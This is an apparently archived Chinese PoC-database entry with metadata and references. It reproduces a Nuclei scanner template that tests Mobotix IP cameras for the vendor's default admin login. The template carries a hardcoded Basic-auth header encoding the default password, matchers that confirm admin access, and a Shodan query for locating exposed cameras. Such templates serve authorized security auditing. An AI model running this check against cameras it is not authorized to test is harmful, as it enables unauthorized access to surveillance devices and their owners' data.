---
title: 'mobotix-default-credentials: Mobotix - Default Login'
cve: ''
severity: 高危
type: ''
vendor: mobotix
product: Mobotix
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/mobotix/mobotix-default-login.yaml
biupoc_url: https://poc.biu.life/ti/ov5WRU8egn_aBLWgIL9UTaqNwfzxnhESWotFxiimvfQWeehWVVJolKBRk3Y6hmI3LXPBihbaW_VU4mFqwhoN3tEsng
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/mobotix/mobotix-default-login.yaml
- https://www.mobotix.com/sites/default/files/2019-12/Mx_QG_MxNAS_MOVE_en_20191220.pdf
- https://community.mobotix.com/t/i-lost-my-username-and-password/3172
- https://www.videoexpertsgroup.com/glossary/mobotix-default-ip-username-password-port
- https://modemly.com/login-to-Mobotix
- https://www.mobotix.com/sites/default/files/2020-01/mx_RM_CameraSoftwareManual_en_200131.pdf
- https://dariusfreamon.wordpress.com/2015/04/20/mobotix-cameras-web-interface-default-admin-credentials/
- https://www.use-ip.co.uk/forum/threads/mobotix-default-password.76/
- https://open-sez.me/default-passwords-mobotix.html
- https://www.mobotix.com/sites/default/files/2024-10/Mx_CyberProtectionGuide_en_20241001.pdf
---

# mobotix-default-credentials: Mobotix - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ov5WRU8egn_aBLWgIL9UTaqNwfzxnhESWotFxiimvfQWeehWVVJolKBRk3Y6hmI3LXPBihbaW_VU4mFqwhoN3tEsng) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Mobotix
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Mobotix contains a default admin login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: mobotix-default-credentials

info:
  name: Mobotix - Default Login
  author: robotshell
  severity: high
  description: Mobotix contains a default admin login vulnerability. An attacker can obtain access to user accounts and access sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://www.mobotix.com/sites/default/files/2020-01/mx_RM_CameraSoftwareManual_en_200131.pdf
  classification:
    cwe-id: CWE-798
    cpe: cpe:2.3:h:mobotix:s14:*:*:*:*:*:*:*:*
  metadata:
    max-request: 2
    shodan-query: title:"Mobotix"
    product: s14
    vendor: mobotix
  tags: mobotix,default-login,webcam,iot,vuln

http:
  - raw:
      - |
        GET /control/userimage.html HTTP/1.1
        Host: {{Hostname}}
      - |
        GET /control/userimage.html HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic YWRtaW46bWVpbnNt

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - "!contains(body_1, 'Admin Menu')"
          - "contains(body_2, 'Admin Menu') || contains(body_2, 'Setup Menu') || contains(body_2, 'Audio on')"
        condition: and

      - type: word
        part: header
        words:
          - 'text/html'

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100a5f6c9e2778c9eac6d680a57723b5786570efa7e7732c851adcca95438e1c8a7022100b6408185ffbd67b84128083506f929f6e4c7cc67c36375930274158e6cc3c3ba:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_mobotix-default-credentials-mobotix-default-login.yaml`](../../pocs/2025/2025_mobotix-default-credentials-mobotix-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/mobotix/mobotix-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/mobotix/mobotix-default-login.yaml
- https://www.mobotix.com/sites/default/files/2019-12/Mx_QG_MxNAS_MOVE_en_20191220.pdf
- https://community.mobotix.com/t/i-lost-my-username-and-password/3172
- https://www.videoexpertsgroup.com/glossary/mobotix-default-ip-username-password-port
- https://modemly.com/login-to-Mobotix
- https://www.mobotix.com/sites/default/files/2020-01/mx_RM_CameraSoftwareManual_en_200131.pdf
- https://dariusfreamon.wordpress.com/2015/04/20/mobotix-cameras-web-interface-default-admin-credentials/
- https://www.use-ip.co.uk/forum/threads/mobotix-default-password.76/
- https://open-sez.me/default-passwords-mobotix.html
- https://www.mobotix.com/sites/default/files/2024-10/Mx_CyberProtectionGuide_en_20241001.pdf
